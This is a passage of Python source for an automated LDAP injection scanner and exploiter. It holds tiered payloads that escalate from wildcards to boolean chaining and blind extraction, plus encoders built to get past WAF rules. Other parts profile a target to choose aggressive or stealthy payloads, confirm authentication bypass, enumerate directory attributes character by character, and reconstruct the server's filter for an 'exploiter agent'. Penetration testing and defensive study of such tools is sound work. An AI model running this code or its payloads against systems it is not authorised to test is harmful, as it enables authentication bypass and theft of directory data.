    def validate(
        self,
        ep:       "Endpoint",
        trigger_param: str,
        trigger_payload: str,
        baseline: "Baseline",
        pipeline: "DetectionPipeline",
        budget:   "AdaptiveBudgetManager",
    ) -> Dict[str, Any]:
        """
        Inject trigger_payload into trigger_param, then probe the OTHER params
        with benign values. Returns cross-param correlation record.
        """
        result = {
            "cross_param_confirmed": False,
            "sibling_anomalies":     [],
            "confidence_boost":      0,
        }

        # Collect sibling params (exclude trigger)
        siblings = [p for p in ep.params if p != trigger_param][:4]
        if not siblings:
            return result

        anomaly_count = 0
        for sibling in siblings:
            if not budget.acquire_injection():
                break

            # Build data: trigger param injected, sibling with safe value,
            # rest with benign defaults
            data = {}
            for p in ep.params:
                if p == trigger_param:
                    data[p] = trigger_payload
                elif p == sibling:
                    data[p] = safe_val(sibling)  # deliberately benign
                else:
                    data[p] = baseline.replay_params.get(p, safe_val(p))

            resp = self._client.send_endpoint(ep, data, phase="verification")
            if resp is None:
                continue

            det = pipeline.run(resp, baseline,
                               Payload(raw=trigger_payload, desc="cross-param",
                                       technique="cross_param",
                                       tier=PayloadTier.TIER1_CORE))
            if det.fired:
                anomaly_count += 1
                result["sibling_anomalies"].append({
                    "sibling": sibling, "score": det.score,
                })

        if anomaly_count >= 2:
            result["cross_param_confirmed"] = True
            result["confidence_boost"]      = 20
        elif anomaly_count == 1:
            result["confidence_boost"]      = 10

        return result


# ═══════════════════════════════════════════════════════════════════════════════
# §V11-ET  EXECUTION TRACER — Structured audit of every decision
# ═══════════════════════════════════════════════════════════════════════════════

class ExecutionTracer:
    """
    V11 — Records every phase decision, payload outcome, and verification step.
    Feeds Phase 5 execution_trace in handoff JSON and HTML report.
    """

    def __init__(self):
        self._trace: List[Dict] = []
        self._lock  = threading.Lock()

    def log(self, phase: str, action: str, detail: str,
            outcome: str = "ok", endpoint: str = "",
            payload: str = "") -> None:
        entry = {
            "ts":       now_iso(),
            "phase":    phase,
            "action":   action,
            "detail":   detail,
            "outcome":  outcome,
            "endpoint": endpoint,
            "payload":  payload[:120] if payload else "",
        }
        with self._lock:
            self._trace.append(entry)

    def get(self) -> List[Dict]:
        with self._lock:
            return list(self._trace)


# ═══════════════════════════════════════════════════════════════════════════════
# §V11-HR  HTML REPORT GENERATOR — Phase 5 structured HTML output
# ═══════════════════════════════════════════════════════════════════════════════

# [removed 195 lines -- class HTMLReportGenerator superseded by core/reporter.py (to_html)]

# ═══════════════════════════════════════════════════════════════════════════════
# §V10-EL  EXTERNAL ENDPOINT LOADER — Ported from HELLHOUND CMDinj v5.5
# ═══════════════════════════════════════════════════════════════════════════════

_STATIC_EXT_LOADER = re.compile(
    r"\.(js|css|png|jpg|jpeg|gif|svg|ico|woff|woff2|ttf|eot|map|"
    r"pdf|zip|webp|bmp|tiff|avif|mp4|mp3|ogg|wav|avi|mov)$", re.I)
_MEDIA_PATH_LOADER = re.compile(
    r"^/(?:img|image|images|avatar|avatars|media|thumb|thumbnails|"
    r"upload|uploads|cdn|files|public|res|resources|favicon|icons|"
    r"photo|photos|static|assets|fonts|dist|covers|banner|banners|"
    r"sprite|sprites|poster|posters|preview|previews)/", re.I)


# ═══════════════════════════════════════════════════════════════════════════════
# §V12-ATM  ADAPTIVE TARGET MODEL — Phase 1 learning + multi-signal LDAP scoring
# ═══════════════════════════════════════════════════════════════════════════════

# [removed 155 lines -- class AdaptiveTargetModel superseded by core/baseline.py + core/discovery/prescore.py]


# ═══════════════════════════════════════════════════════════════════════════════
# §V12-FDD  FEEDBACK-DRIVEN DISCOVERY — Phase 2 adaptive endpoint scoring
# ═══════════════════════════════════════════════════════════════════════════════

class FeedbackDrivenDiscovery:
    """
    V12 Phase 2 — Scores and re-ranks discovered endpoints using live feedback.

    Algorithm:
      1. Probe each endpoint with a benign request — observe input reflection,
         state changes, or LDAP-suggestive response patterns.
      2. Compute a FeedbackScore combining: reflection_score, state_score,
         timing_score, error_score.
      3. Re-rank endpoints so high-score ones get injection priority.
      4. Flag endpoints showing input reflection for parameter expansion.
    """

    @dataclass
    class FeedbackScore:
        ep_key:          str
        reflection:      bool   = False   # target reflects param input in response
        state_change:    bool   = False   # new session cookie appeared
        timing_spike:    bool   = False   # response took >2× baseline
        error_signal:    bool   = False   # 5xx or LDAP error in body
        total:           float  = 0.0

    def __init__(self, client: "HTTPClient", cfg: "ScanConfig",
                 budget: "AdaptiveBudgetManager"):
        self._client = client
        self._cfg    = cfg
        self._budget = budget
        self._lock   = threading.Lock()
        self._scores: Dict[str, "FeedbackDrivenDiscovery.FeedbackScore"] = {}

    def probe_endpoint(
        self, ep: "Endpoint", model: "AdaptiveTargetModel"
    ) -> "FeedbackDrivenDiscovery.FeedbackScore":
        """Probe one endpoint and update AdaptiveTargetModel."""
        score = self.FeedbackScore(ep_key=ep.key)

        if not self._budget.acquire_for_phase("tier0"):
            return score

        # Use a benign but distinctive probe value so we can detect reflection
        probe_val = f"agent389probe_{ep.key[:6]}"
        data = {p: (probe_val if i == 0 else safe_val(p))
                for i, p in enumerate(ep.params[:3])}

        before_cookies: Set[str] = set(self._client._get_session(AuthState.UNAUTH).cookies.keys())
        t0 = time.monotonic()

        resp = self._client.send_endpoint(ep, data, phase="tier0")
        if resp is None:
            model.observe_rejection(ep.key)
            return score

        elapsed = time.monotonic() - t0
        after_cookies: Set[str] = set(resp.cookies.keys()) | set(self._client._get_session(AuthState.UNAUTH).cookies.keys())

        body = resp.text or ""

        # Input reflection detection
        if probe_val in body:
            score.reflection = True
            score.total      += 15.0

        # Session state change
        new_c = after_cookies - before_cookies
        if new_c:
            score.state_change = True
            score.total        += 10.0

        # Timing spike — compare against 2× the timeout-baseline proxy
        if elapsed > (self._cfg.timeout * 0.3):
            score.timing_spike = True
            score.total        += 8.0

        # Error signal in body
        if resp.status_code >= 500 or LDAP_ERRORS_RE.search(body):
            score.error_signal = True
            score.total        += 12.0

        # Feed into model
        model.observe_response(
            ep_key        = ep.key,
            resp_text     = body,
            resp_headers  = dict(resp.headers),
            resp_status   = resp.status_code,
            cookies_before= before_cookies,
            cookies_after = after_cookies,
        )

        with self._lock:
            self._scores[ep.key] = score
        return score

    def rerank(
        self, eps: List["Endpoint"], model: "AdaptiveTargetModel"
    ) -> List["Endpoint"]:
        """
        Re-rank endpoints merging FeedbackScore + AdaptiveTargetModel score.
        Runs probes in a thread pool (respects budget).
        """
        with ThreadPoolExecutor(
            max_workers=min(self._cfg.threads, 6),
            thread_name_prefix="fdd"
        ) as pool:
            futs = {pool.submit(self.probe_endpoint, ep, model): ep
                    for ep in eps[:30]}   # probe top-30 only
            for fut in as_completed(futs):
                try:
                    fut.result()
                except Exception:
                    pass

        def _combined(ep: "Endpoint") -> float:
            fb = self._scores.get(ep.key)
            fb_score = fb.total if fb else 0.0
            return ep.ldap_prob + fb_score + model.get_ep_score(ep.key)

        reranked = sorted(eps, key=_combined, reverse=True)
        expanded = self._expand_reflecting(reranked)
        return expanded

    def _expand_reflecting(
        self, eps: List["Endpoint"]
    ) -> List["Endpoint"]:
        """
        For endpoints where input is reflected, add common LDAP-relevant
        parameter names if not already present (context-aware expansion).
        """
        _EXPAND_PARAMS = ["search", "query", "filter", "username",
                          "uid", "cn", "member", "dn", "sAMAccountName"]
        for ep in eps:
            fb = self._scores.get(ep.key)
            if fb and fb.reflection and len(ep.params) < 8:
                for p in _EXPAND_PARAMS:
                    if p not in ep.params:
                        ep.params.append(p)
        return eps


# ═══════════════════════════════════════════════════════════════════════════════
# §V12-DPR  DYNAMIC PAYLOAD REFINER — Phase 3 adaptive payload complexity
# ═══════════════════════════════════════════════════════════════════════════════

class DynamicPayloadRefiner:
    """
    V12 Phase 3 — When a probe triggers a partial anomaly (not full confirm),
    escalate payload complexity iteratively:
      Level 0: wildcard probes (*)
      Level 1: simple filter manipulation (*(objectClass=*))
      Level 2: boolean chaining (*(|(uid=*)(uid=admin)))
      Level 3: nested OR conditions (*(|(cn=*)(|(ou=*)(dc=*))))
      Level 4: complex blind extraction filters

    Also tracks timing deviation per escalation level.
    """

    _LEVELS: List[List[str]] = [
        # Level 0 — minimal
        ["*", "**"],
        # Level 1 — basic filter
        ["*(objectClass=*)", "*(|(objectClass=person))", ")(cn=*"],
        # Level 2 — boolean chaining
        ["*(|(uid=*)(uid=admin))", "admin*)(%26(|", "*(|(cn=*)(|(uid=*)))"],
        # Level 3 — nested OR
        ["*(|(cn=*)(|(ou=*)(dc=*)))", "*(|(objectClass=person)(|(uid=*)(cn=*)))"],
        # Level 4 — blind extraction
        ["*(cn=" + chr(ord('a') + i) + "*)" for i in range(3)],
    ]

    def __init__(self, client: "HTTPClient", pipeline: "DetectionPipeline",
                 budget: "AdaptiveBudgetManager", cfg: "ScanConfig"):
        self._client   = client
        self._pipeline = pipeline
        self._budget   = budget
        self._cfg      = cfg

    def refine(
        self, ep: "Endpoint", param: str,
        baseline: "Baseline",
        partial_result: "DetectionResult",
    ) -> Tuple[Optional["Payload"], Optional["DetectionResult"]]:
        """
        Escalate payload complexity starting from the level that triggered
        partial_result.score. Returns the first escalation that produces
        a full signal, or None.
        """
        # Choose start level based on partial score
        if partial_result.score < 2.0:
            start = 1
        elif partial_result.score < 4.0:
            start = 2
        else:
            start = 3

        for level in range(start, len(self._LEVELS)):
            for raw in self._LEVELS[level]:
                if not self._budget.acquire_injection():
                    return None, None

                pl = Payload(
                    raw       = raw,
                    desc      = f"dpr_level{level}",
                    technique = f"adaptive_l{level}",
                    tier      = PayloadTier.TIER1_CORE,
                    priority  = 8 - level,
                )
                data = build_injection_data(
                    ep, param, raw, self._cfg.deterministic_suffix)
                resp = self._client.send_endpoint(ep, data, phase="injection")
                if resp is None:
                    continue

                t0 = time.monotonic()
                result = self._pipeline.run(resp, baseline, pl)
                elapsed = time.monotonic() - t0

                # Timing spike at this level is itself a signal
                if elapsed > baseline.median_time * 2.0 and not result.fired:
                    result = DetectionResult(
                        fired    = True,
                        score    = 3.5,
                        signals  = [DetectionSignal(
                            detector  = "TimingRefiner",
                            score     = 3.5,
                            indicator = f"level{level}_timing_spike",
                            evidence  = f"elapsed={elapsed:.3f}s baseline={baseline.median_time:.3f}s",
                        )],
                        severity = Severity.MEDIUM,
                        evidence = f"timing_spike @level{level}",
                    )

                if result.fired and result.score >= 3.0:
                    vprint(f"  [DPR] Level {level} escalation confirmed: {raw[:40]!r}")
                    return pl, result

        return None, None


# ═══════════════════════════════════════════════════════════════════════════════
# §V12-TPE  TARGET PROFILER ENGINE — Phase 4 pre-injection characterization
# ═══════════════════════════════════════════════════════════════════════════════

class TargetProfilerEngine:
    """
    V12 Phase 4 — Before escalating injection complexity, profiles the target:
      - Input reflection: does param value appear in response?
      - Error verbosity: does it leak stack traces or LDAP error codes?
      - Sanitization level: are special chars stripped or escaped?
      - Session sensitivity: does auth state change on injection?

    Produces a TargetProfile that governs Phase 4 escalation strategy:
      LENIENT  → escalate fast, use aggressive payloads
      MODERATE → standard escalation
      HARDENED → slow, stealthy, evasive payloads first
    """

    @dataclass
    class TargetProfile:
        reflects_input:    bool  = False
        leaks_errors:      bool  = False
        strips_specials:   bool  = False
        sanitizes_parens:  bool  = False
        session_sensitive: bool  = False
        strategy:          str   = "MODERATE"   # LENIENT|MODERATE|HARDENED
        special_chars_safe: List[str] = field(default_factory=list)

    _PROBE_SPECIALS = ["*", "(", ")", "\\", "\x00", "&", "|"]

    def __init__(self, client: "HTTPClient", pipeline: "DetectionPipeline",
                 cfg: "ScanConfig"):
        self._client   = client
        self._pipeline = pipeline
        self._cfg      = cfg
        self._cache:   Dict[str, "TargetProfilerEngine.TargetProfile"] = {}

    def profile(
        self, ep: "Endpoint", param: str, baseline: "Baseline"
    ) -> "TargetProfilerEngine.TargetProfile":
        """Profile a single endpoint+param. Cached per endpoint key."""
        if ep.key in self._cache:
            return self._cache[ep.key]

        profile = self.TargetProfile()

        # ── Probe 1: Input reflection ─────────────────────────────────────────
        marker  = f"agent389_probe_{uuid.uuid4().hex[:6]}"
        data    = build_injection_data(ep, param, marker, self._cfg.deterministic_suffix)
        resp    = self._client.send_endpoint(ep, data, phase="tier0")
        if resp and marker in (resp.text or ""):
            profile.reflects_input = True

        # ── Probe 2: Error verbosity ──────────────────────────────────────────
        err_data = build_injection_data(ep, param,
                                        ")(invalid_filter_test", self._cfg.deterministic_suffix)
        resp2    = self._client.send_endpoint(ep, err_data, phase="tier0")
        if resp2 and (LDAP_ERRORS_RE.search(resp2.text or "")
                      or resp2.status_code == 500):
            profile.leaks_errors = True

        # ── Probe 3: Special char sanitization ───────────────────────────────
        safe_chars: List[str] = []
        for ch in self._PROBE_SPECIALS:
            dat  = build_injection_data(ep, param, ch, self._cfg.deterministic_suffix)
            resp3 = self._client.send_endpoint(ep, dat, phase="tier0")
            if resp3 and ch in (resp3.text or ""):
                safe_chars.append(ch)  # char was NOT stripped
        profile.special_chars_safe = safe_chars
        profile.strips_specials    = len(safe_chars) < 3
        profile.sanitizes_parens   = "(" not in safe_chars and ")" not in safe_chars

        # ── Probe 4: Session sensitivity ─────────────────────────────────────
        before  = set(self._client._get_session(AuthState.UNAUTH).cookies.keys())
        inj_dat = build_injection_data(ep, param, "*", self._cfg.deterministic_suffix)
        resp4   = self._client.send_endpoint(ep, inj_dat, phase="tier0")
        if resp4:
            after = set(resp4.cookies.keys())
            if after - before:
                profile.session_sensitive = True

        # ── Strategy decision ─────────────────────────────────────────────────
        hardened_signals = sum([
            profile.strips_specials,
            profile.sanitizes_parens,
            not profile.leaks_errors,
        ])
        lenient_signals  = sum([
            profile.reflects_input,
            profile.leaks_errors,
            len(safe_chars) >= 4,
        ])

        if lenient_signals >= 2:
            profile.strategy = "LENIENT"
        elif hardened_signals >= 2:
            profile.strategy = "HARDENED"
        else:
            profile.strategy = "MODERATE"

        self._cache[ep.key] = profile
        vprint(f"  [TPE] {ep.url}:{param} → strategy={profile.strategy} "
               f"safe_chars={safe_chars} reflect={profile.reflects_input}")
        return profile

    def strategy_payload_limit(self, profile: "TargetProfilerEngine.TargetProfile") -> int:
        """How many T1 payloads to run based on strategy."""
        return {"LENIENT": 12, "MODERATE": 8, "HARDENED": 5}.get(profile.strategy, 8)


# ═══════════════════════════════════════════════════════════════════════════════
# §V12-EV  EXPLOIT VALIDATOR — Phase 5 reliability confirmation
# ═══════════════════════════════════════════════════════════════════════════════

# [removed 80 lines -- class ExploitValidator superseded by core/exploit_validation.py (run_exploit_validation_stage)]


# ═══════════════════════════════════════════════════════════════════════════════
# §V13-DNS  PASSIVE DNS ENUMERATOR — Phase 1 silent pre-scan
# ═══════════════════════════════════════════════════════════════════════════════

class PassiveDNSEnumerator:
    """V13 — Query A/AAAA/MX/NS/CNAME/TXT/SRV before any active probe. Confidence=85."""
    _RDTYPES   = ["A", "AAAA", "MX", "NS", "CNAME", "TXT", "SRV", "SOA"]
    _SRV_NAMES = ["_ldap._tcp", "_ldaps._tcp", "_gc._tcp",
                  "_kerberos._tcp", "_http._tcp", "_https._tcp"]
    _PORT_MAP  = {"A":[80,443], "AAAA":[80,443], "MX":[25,465,587], "NS":[53]}
    _CONF      = 85

    def __init__(self, domain: str, registry: "EndpointDeduplicationRegistry"):
        self._domain   = domain
        self._registry = registry
        self._results: List[Dict] = []

    def enumerate(self) -> List[Dict]:
        try:
            import dns.resolver as _res
            resolver           = _res.Resolver()
            resolver.timeout   = 4
            resolver.lifetime  = 6
        except ImportError:
            warn("dnspython not installed — passive DNS skipped (pip install dnspython)")
            return []

        host = self._domain
        for rtype in self._RDTYPES:
            try:
                answers = resolver.resolve(host, rtype, raise_on_no_answer=False)
                for rdata in answers:
                    rdstr = rdata.to_text()
                    for p in self._PORT_MAP.get(rtype, []):
                        self._registry.register(
                            rdstr.rstrip("."), p, f"DNS_{rtype}",
                            {"origin": "passive_dns", "record": rdstr},
                            confidence=self._CONF)
                    self._results.append({"type": rtype, "value": rdstr})
            except Exception:
                pass

        for srv in self._SRV_NAMES:
            try:
                import dns.resolver as _res
                answers = _res.resolve(f"{srv}.{host}", "SRV",
                                       raise_on_no_answer=False)
                for rdata in answers:
                    target = rdata.target.to_text().rstrip(".")
                    port   = int(rdata.port)
                    proto  = "LDAPS" if "ldaps" in srv or port == 636 else "LDAP"
                    self._registry.register(
                        target, port, proto,
                        {"srv": srv, "priority": rdata.priority, "origin": "srv_dns"},
                        confidence=90)
                    self._results.append({"type":"SRV","target":target,"port":port})
            except Exception:
                pass

        info(f"  [PassiveDNS] {len(self._results)} DNS records — {host}")
        return self._results


# ═══════════════════════════════════════════════════════════════════════════════
# §V13-CT   CERT TRANSPARENCY FETCHER — Phase 1 subdomain discovery via crt.sh
# ═══════════════════════════════════════════════════════════════════════════════

class CertTransparencyFetcher:
    """V13 — Query crt.sh for certificate transparency logs. Confidence=80."""
    _API     = "https://crt.sh/?q=%.{domain}&output=json"
    _TIMEOUT = 10

    def __init__(self, domain: str, registry: "EndpointDeduplicationRegistry",
                 session: requests.Session):
        self._domain   = domain
        self._registry = registry
        self._session  = session

    def fetch(self) -> List[str]:
        url = self._API.format(domain=self._domain)
        try:
            resp  = self._session.get(url, timeout=self._TIMEOUT, verify=True)
            if resp.status_code != 200:
                return []
            entries = resp.json()
        except Exception as exc:
            warn(f"  [CertTransparency] crt.sh failed: {exc}")
            return []

        seen: Set[str] = set()
        out:  List[str] = []
        for e in entries:
            for hn in e.get("name_value", "").splitlines():
                hn = hn.strip().lstrip("*.")
                if hn and hn not in seen and self._domain in hn:
                    seen.add(hn)
                    out.append(hn)
                    self._registry.register(
                        hn, 443, "HTTPS",
                        {"source":"cert_transparency",
                         "not_before": e.get("not_before","")},
                        confidence=80)
                    self._registry.register(
                        hn, 80, "HTTP",
                        {"source":"cert_transparency"}, confidence=75)
        info(f"  [CertTransparency] {len(out)} hostnames via crt.sh — {self._domain}")
        return out


# ═══════════════════════════════════════════════════════════════════════════════
# §V13-REG  ENDPOINT DEDUPLICATION REGISTRY — Hash-keyed cross-phase asset store
# ═══════════════════════════════════════════════════════════════════════════════

class EndpointDeduplicationRegistry:
    """V13 — sha1(ip:port:protocol) keyed. On collision, merges not duplicates."""

    @dataclass
    class AssetRecord:
        ip:         str
        port:       int
        protocol:   str
        confidence: int
        metadata:   Dict      = field(default_factory=dict)
        sources:    List[str] = field(default_factory=list)

    def __init__(self):
        self._store: Dict[str, "EndpointDeduplicationRegistry.AssetRecord"] = {}
        self._lock  = threading.Lock()

    @staticmethod
    def _key(ip: str, port: int, protocol: str) -> str:
        import hashlib
        return hashlib.sha1(
            f"{ip.lower().rstrip('.')}:{port}:{protocol.upper()}".encode()
        ).hexdigest()[:16]

    def register(self, ip: str, port: int, protocol: str,
                 metadata: Dict, confidence: int = 50) -> str:
        key = self._key(ip, port, protocol)
        with self._lock:
            if key in self._store:
                rec             = self._store[key]
                rec.confidence  = max(rec.confidence, confidence)
                for k, v in metadata.items():
                    rec.metadata.setdefault(k, v)
                src = metadata.get("source") or metadata.get("origin", "")
                if src and src not in rec.sources:
                    rec.sources.append(src)
            else:
                src = metadata.get("source") or metadata.get("origin", "")
                self._store[key] = self.AssetRecord(
                    ip=ip, port=port, protocol=protocol,
                    confidence=confidence, metadata=dict(metadata),
                    sources=[src] if src else [])
        return key

    def all_records(self) -> List["EndpointDeduplicationRegistry.AssetRecord"]:
        with self._lock:
            return list(self._store.values())

    def summary(self) -> Dict:
        recs = self.all_records()
        return {
            "total":        len(recs),
            "high_conf":    sum(1 for r in recs if r.confidence >= 80),
            "ldap_entries": sum(1 for r in recs
                                if r.protocol.upper() in ("LDAP","LDAPS","LDAP_GC")),
        }


# ═══════════════════════════════════════════════════════════════════════════════
# §V13-AST  ADAPTIVE SCAN THROTTLER — Rolling error-rate auto-throttle
# ═══════════════════════════════════════════════════════════════════════════════

class AdaptiveScanThrottler:
    """V13 — 10-probe rolling window. >30% error rate → halve delay + jitter."""
    _WINDOW      = 10
    _THROTTLE_AT = 0.30
    _HEAL_AT     = 0.10

    def __init__(self, base_delay: float = 0.0):
        self._base_delay    = base_delay
        self._current_delay = base_delay
        self._window:       deque = deque(maxlen=self._WINDOW)
        self._lock          = threading.Lock()
        self._throttled     = False
        self.adjustments    = 0

    def record(self, ok: bool) -> None:
        with self._lock:
            self._window.append(0 if ok else 1)
            if len(self._window) == self._WINDOW:
                self._evaluate()

    def _evaluate(self) -> None:
        rate = sum(self._window) / len(self._window)
        if rate > self._THROTTLE_AT and not self._throttled:
            self._current_delay = max(self._current_delay * 2, 0.5)
            self._current_delay += random.uniform(0, self._current_delay * 0.3)
            self._throttled     = True
            self.adjustments   += 1
            warn(f"  [Throttler] Rate-limit detected (err={rate:.0%}) "
                 f"→ delay={self._current_delay:.2f}s")
        elif rate < self._HEAL_AT and self._throttled:
            self._current_delay = self._base_delay
            self._throttled     = False
            info(f"  [Throttler] Error rate healed → delay restored")

    def sleep(self) -> None:
        d = self._current_delay
        if d > 0:
            time.sleep(d + random.uniform(0, d * 0.1))


# ═══════════════════════════════════════════════════════════════════════════════
# §V13-FE   FILTER EVASION ENCODER — Encoded LDAP payload variants
# ═══════════════════════════════════════════════════════════════════════════════

class FilterEvasionEncoder:
    """V13 — \2A hex, URL, double-URL, mixed-case variants to bypass WAF rules."""
    _LDAP_HEX = {
        "*":"\\2a","(":"\\28",")":"\\29","\\":"\\5c",
        "\0":"\\00","&":"\\26","|":"\\7c","!":"\\21",
    }

    @staticmethod
    def ldap_hex(payload: str, full: bool = False) -> str:
        if not full:
            return payload.replace("*", "\\2a")
        return "".join(FilterEvasionEncoder._LDAP_HEX.get(c, c) for c in payload)

    @staticmethod
    def url_enc(payload: str) -> str:
        return quote(payload, safe="")

    @staticmethod
    def double_url(payload: str) -> str:
        return quote(quote(payload, safe=""), safe="")

    @classmethod
    def all_variants(cls, payload: str) -> List[Tuple[str, str]]:
        return [
            ("raw",          payload),
            ("ldap_hex",     cls.ldap_hex(payload, full=False)),
            ("ldap_hex_full",cls.ldap_hex(payload, full=True)),
            ("url_enc",      cls.url_enc(payload)),
            ("double_url",   cls.double_url(payload)),
        ]

    @classmethod
    def evasion_payload_objects(cls, base_list: List[str]) -> List["Payload"]:
        out: List[Payload] = []
        for raw in base_list:
            for enc, variant in cls.all_variants(raw):
                if enc == "raw":
                    continue
                out.append(Payload(raw=variant, desc=f"evasion_{enc}", technique=f"filter_evasion_{enc}", tier=PayloadTier.TIER3_WAF, priority=5))
        return out


# ═══════════════════════════════════════════════════════════════════════════════
# §V13-BF   BEHAVIORAL FINGERPRINTER — Phase 1 timing baseline with benign filters
# ═══════════════════════════════════════════════════════════════════════════════

class BehavioralFingerprinter:
    """V13 — Benign LDAP-style filter probes to build timing baseline per endpoint."""
    _PROBES = [
        ("valid_nonexist",  "(uid=nonexistentuser_agent389_probe)"),
        ("empty",           ""),
        ("wildcard_uid",    "(uid=*)"),
        ("objectclass_any", "(objectClass=*)"),
    ]

    def __init__(self, client: "HTTPClient", cfg: "ScanConfig",
                 throttler: "AdaptiveScanThrottler"):
        self._client    = client
        self._cfg       = cfg
        self._throttler = throttler
        self._baselines: Dict[str, float] = {}

    def fingerprint(self, ep: "Endpoint", param: str) -> Dict[str, float]:
        timings: Dict[str, float] = {}
        for label, filt in self._PROBES:
            data = build_injection_data(ep, param, filt,
                                        self._cfg.deterministic_suffix)
            t0   = time.monotonic()
            resp = self._client.send_endpoint(ep, data, phase="tier0")
            el   = time.monotonic() - t0
            ok   = resp is not None and resp.status_code < 500
            self._throttler.record(ok)
            timings[label] = round(el, 4)
            self._throttler.sleep()

        vals = sorted(timings.values())
        med  = vals[len(vals) // 2]
        timings["median"] = med
        self._baselines[ep.key] = med
        vprint(f"  [BehavFP] {ep.url}:{param} median={med:.3f}s")
        return timings

    def get_baseline(self, ep_key: str) -> float:
        return self._baselines.get(ep_key, 0.5)


# ═══════════════════════════════════════════════════════════════════════════════
# §V13-BDE  BASELINE DEVIATION ENGINE — Phase 3 per-param deviation scoring
# ═══════════════════════════════════════════════════════════════════════════════

# [removed 90 lines -- class BaselineDeviationEngine superseded by core/baseline.py (BaselineCollector + VolatilityClass)]


# ═══════════════════════════════════════════════════════════════════════════════
# §V13-WRM  WEIGHTED RISK MODEL — Phase 3 multi-factor composite scoring
# ═══════════════════════════════════════════════════════════════════════════════

# [removed 43 lines -- class WeightedRiskModel superseded by core/scoring.py + core/models.py VerificationGrade]


# ═══════════════════════════════════════════════════════════════════════════════
# §V13-AC   ANOMALY CORRELATOR — Cross-param exponential risk amplification
# ═══════════════════════════════════════════════════════════════════════════════

# [removed 21 lines -- class AnomalyCorrelator superseded by core/fp_filter.py + core/detection_pipeline.py]


# ═══════════════════════════════════════════════════════════════════════════════
# §V13-SV   STATE VALIDATOR — Phase 4 post-injection session/auth state check
# ═══════════════════════════════════════════════════════════════════════════════

class StateValidator:
    """V13 — After suspected auth bypass, confirm session state changed."""
    _AUTH_RE = re.compile(
        r"logged.in|welcome|dashboard|admin.panel|authenticated|"
        r"sign.out|logout|my.account|hello,?\s+\w+", re.I)
    _ID_RE   = re.compile(
        r"user(?:name)?[\"'\s:=]+([a-zA-Z0-9_@.-]{2,40})", re.I)

    @dataclass
    class Result:
        confirmed_bypass: bool      = False
        new_cookies:      List[str] = field(default_factory=list)
        auth_marker:      bool      = False
        identity:         str       = ""
        narrative:        str       = ""

    def __init__(self, client: "HTTPClient"):
        self._client = client

    def validate(self, ep: "Endpoint", param: str,
                 payload: str, baseline_body: str,
                 cfg: "ScanConfig") -> "StateValidator.Result":
        res = self.Result()
        before = set(self._client._get_session(AuthState.UNAUTH).cookies.keys())
        resp   = self._client.send_endpoint(
            ep,
            build_injection_data(ep, param, payload,
                                 cfg.deterministic_suffix),
            phase="verification")
        if resp is None:
            res.narrative = "no_response"
            return res

        after      = set(resp.cookies.keys()) | set(self._client._get_session(AuthState.UNAUTH).cookies.keys())
        new_c      = list(after - before)
        body       = resp.text or ""
        res.new_cookies = new_c

        if self._AUTH_RE.search(body) and not self._AUTH_RE.search(baseline_body):
            res.auth_marker = True
            res.narrative  += "auth_marker_appeared "
        m = self._ID_RE.search(body)
        if m:
            res.identity    = m.group(1).strip()
            res.narrative  += f"identity={res.identity} "

        res.confirmed_bypass = bool(new_c) or res.auth_marker
        if res.confirmed_bypass:
            res.narrative += "AUTH_BYPASS_STATE_CONFIRMED"
        return res


# ═══════════════════════════════════════════════════════════════════════════════
# §V13-DEP  DATA EXTRACTION PROBE — Phase 4 benign attribute retrieval
# ═══════════════════════════════════════════════════════════════════════════════

class DataExtractionProbe:
    """V13 — Safe read-only attribute probes to validate injection depth."""
    _ATTR_FILTERS = [
        ("cn_wildcard", "*(cn=*)"),
        ("uid_admin",   "*(uid=admin*)"),
        ("mail_any",    "*(mail=*)"),
        ("objectclass", "*(objectClass=person)"),
        ("all_objects", "*(objectClass=*)"),
    ]
    _ENUM_CHARS = list("abcdefghijklmnopqrstuvwxyz0123456789")

    def __init__(self, client: "HTTPClient", cfg: "ScanConfig",
                 budget: "AdaptiveBudgetManager"):
        self._client = client
        self._cfg    = cfg
        self._budget = budget

    def probe(self, ep: "Endpoint", param: str,
              baseline: "Baseline") -> Dict[str, Any]:
        result: Dict[str, Any] = {
            "attr_triggered": [], "enum_chars": [],
            "extraction_confidence": 0, "response_variations": {},
        }
        blen = len(baseline.body or "")

        for label, filt in self._ATTR_FILTERS:
            if not self._budget.acquire_for_phase("verification"):
                break
            resp = self._client.send_endpoint(
                ep,
                build_injection_data(ep, param, filt, self._cfg.deterministic_suffix),
                phase="verification")
            if resp is None:
                continue
            delta = abs(len(resp.text or "") - blen)
            if delta > 30:
                result["attr_triggered"].append(
                    {"filter": label, "body_delta": delta})
                result["extraction_confidence"] = min(
                    result["extraction_confidence"] + 15, 100)

        for ch in self._ENUM_CHARS[:8]:
            if not self._budget.acquire_for_phase("verification"):
                break
            resp = self._client.send_endpoint(
                ep,
                build_injection_data(ep, param, f"*(uid={ch}*)",
                                     self._cfg.deterministic_suffix),
                phase="verification")
            if resp is None:
                continue
            body_len = len(resp.text or "")
            result["response_variations"][ch] = body_len
            if abs(body_len - blen) > 40:
                result["enum_chars"].append(ch)
                result["extraction_confidence"] = min(
                    result["extraction_confidence"] + 5, 100)

        return result



# ═══════════════════════════════════════════════════════════════════════════════
# §V14-LFR  LDAP FILTER RECONSTRUCTOR — Infer original filter template
# ═══════════════════════════════════════════════════════════════════════════════

class LDAPFilterReconstructor:
    """
    V14 — Idea #2 from enterprise tool analysis.
    When TRUE probe fires (*(cn=*)) and FALSE probe doesn't (*(cn=\x00NOMATCH)):
    infer the original LDAP filter structure from behavioral oracle responses.
    Tells the exploiter agent EXACTLY what filter to break.
    """
    _TRUE_MARKERS  = ["*(cn=*)", "*(uid=*)", "*(objectClass=*)"]
    _FALSE_MARKERS = ["*(cn=\x00NOMATCH__agent389)", "*(uid=\x00NOMATCH__agent389)"]
    _ATTR_PROBES   = ["uid", "cn", "mail", "sAMAccountName", "userPrincipalName",
                      "memberOf", "objectClass", "employeeID", "department"]

    def __init__(self, client: "HTTPClient", cfg: "ScanConfig",
                 budget: "AdaptiveBudgetManager"):
        self._client = client
        self._cfg    = cfg
        self._budget = budget

    def reconstruct(self, ep: "Endpoint", param: str,
                    baseline: "Baseline") -> Dict[str, Any]:
        """
        Probe with TRUE/FALSE pairs per attribute to infer filter template.
        Returns dict: { inferred_filter, injectable_attrs, confidence }
        """
        result = {"inferred_filter": "", "injectable_attrs": [], "confidence": 0}
        blen   = len(baseline.body or "")
        confirmed_attrs: List[str] = []

        for attr in self._ATTR_PROBES:
            if not self._budget.acquire_for_phase("verification"):
                break

            # TRUE probe for this attr
            true_pl = f"*({attr}=*)"
            data_t  = build_injection_data(ep, param, true_pl,
